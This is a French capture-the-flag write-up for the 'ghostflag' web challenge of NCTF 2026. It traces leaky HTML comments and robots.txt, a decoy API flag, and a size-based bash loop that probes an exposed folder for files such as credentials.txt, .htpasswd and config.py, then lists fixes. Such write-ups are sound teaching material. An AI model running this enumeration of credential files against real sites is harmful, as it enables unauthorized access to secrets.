---
title: "NCTF 2026 : ghostflag (fuite d'information + énumération de dossier)"
description: "Des commentaires HTML trop bavards et un dossier public : la sécurité par l'obscurité ne tient pas."
date: 2026-11-30 11:40:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | NCTF 2026 (CTF national du Togo) |
| **Catégorie** | Web (easy, 100 pts) |
| **Flag** | `NCTF{cf96ef418e8fc7356f5c3ccf}` |
| **Résolu par** | **5KY11D01** |

---

![ghostflag : aperçu](/assets/img/posts/nctf/nctf-ghostflag-01-brief.svg){: .shadow .rounded-10 }


### Write-up de ghostflag

Un site « d'agence » qui fuit ses propres secrets via des commentaires HTML bavards, puis cache le flag dans un dossier public. Le challenge consiste à distinguer le vrai du faux et à comprendre que la sécurité par l'obscurité n'est pas de la sécurité.

> L'URL d'instance ci-dessous est propre à chaque joueur et éphémère.
{: .prompt-info }

#### Reconnaissance

Lire tout le code source, y compris les commentaires HTML :

```bash
curl -s -i --http1.1 https://ie2icpopepl35ust.t.ctf.tg/
```

Les commentaires nous donnent le chemin :

```html
<!-- Le dossier /secret_files/fnd_password/ contient les mots de passe
     des agents dormants. NE PAS EXPOSER CE DOSSIER AU PUBLIC ! -->
<!-- Pattern de sauvegarde : backup_dd_mm_yyyy.sql -->
<!-- Serveur : Apache 2.4.57 | Flask 3.0.0 | Python 3.11 -->
```

`robots.txt` confirme les dossiers sensibles :

```
Disallow: /secret_files/
Disallow: /backup
Disallow: /admin
```

Le front JS poste vers `/api/agent/check` avec `{"agent_id": "..."}`.

#### Premier piège : l'API au faux flag

```bash
curl -s -X POST https://ie2icpopepl35ust.t.ctf.tg/api/agent/check \
  -H 'Content-Type: application/json' -d '{"agent_id":"GHOST-0001"}'
# {"message":"Acces accorde. NCTF{FAK3_F14G_TR0P_F4CILE_OUBIEN?}.","status":"authenticated"}
```

`FAK3_F14G_TR0P_F4CILE_OUBIEN?` en leet veut dire « fake flag trop facile ou bien ? » : un leurre. N'importe quel id `GHOST-*` renvoie la même chaîne, il n'y a donc aucune vraie vérification derrière.

#### Le comportement « catch-all »

Toute URL inconnue renvoie la page d'accueil (2806 octets) avec un 200 au lieu d'un vrai 404 :

```bash
curl -s https://ie2icpopepl35ust.t.ctf.tg/inexistant -o /dev/null -w 'taille=%{size_download}\n'
# taille=2806
```

L'énumération ne peut donc pas se fier au code HTTP ; on se fie à la **taille** : tout ce qui ne fait pas 2806 octets est un vrai fichier. `/admin` et `/backup` renvoient `403`, des culs-de-sac.

#### Exploitation : énumérer le dossier secret

```bash
base=https://ie2icpopepl35ust.t.ctf.tg
dir=/secret_files/fnd_password
for n in flag.txt flag.json credentials.txt passwords.txt backup.txt \
         agents.txt config.py .htpasswd secret.txt message.txt; do
  curl -s --max-time 15 "$base$dir/$n" -o /tmp/b
  s=$(wc -c </tmp/b)
  if [ "$s" != "2806" ] && [ "$s" -gt 0 ]; then echo "=== $n ($s) ==="; cat /tmp/b; echo; fi
done
```

Sortie :

```
=== credentials.txt (94) ===   OLD CREDENTIALS - DEPRECATED ... (leurre)
=== backup.txt (165) ===       Hash: $2y$10$... Note : ce hash est un leurre (leurre)
=== flag.json (134) ===
{
    "mission": "ECHO-7",
    "flag": "NCTF{cf96ef418e8fc7356f5c3ccf}",
    "agent": "ECHO-7-ALPHA",
    "clearance": "TOP_SECRET"
}
```

`flag.json` référence la Mission ECHO-7, en cohérence avec la carte de la page d'accueil, ce qui confirme que c'est le bon. **Flag :** `NCTF{cf96ef418e8fc7356f5c3ccf}`

#### La logique et les failles

Une très mauvaise habitude courante : mettre des données sensibles à des endroits accessibles au public, en pensant que personne ne les trouvera. Les failles : (1) des commentaires HTML bavards laissés en production qui révèlent la structure interne ; (2) un dossier sensible exposé sans authentification ; (3) aucun contrôle d'accès sur ses fichiers ; (4) une route catch-all qui renvoie 200 partout, censée gêner l'énumération mais qui ne protège rien ; (5) des leurres (faux flag d'API, faux hash) qui ralentissent sans sécuriser.

#### Comment corriger toutes les failles

- **Supprimer tous les commentaires sensibles** du HTML/JS avant la production (pas de chemins internes, de stack, de formats de sauvegarde).
- **Sortir les fichiers secrets de la racine web.** Un fichier comme `flag.json` ne devrait jamais être servable.
- **Protéger les fichiers par une authentification réelle** (contrôle côté serveur, pas une regex `GHOST-\d{4}`) et des permissions correctes (`deny all` sur `/secret_files/` au niveau nginx, pas seulement un `Disallow` dans `robots.txt` qui ne fait qu'indiquer le dossier).
- **Renvoyer de vrais 404** pour les ressources inexistantes ; supprimer les leurres ; ne jamais stocker d'identifiants, même « périmés », dans des fichiers accessibles.


![ghostflag : exécution](/assets/img/posts/nctf/nctf-ghostflag-02-run.svg){: .shadow .rounded-10 }

---

*Challenge résolu par **5KY11D01***
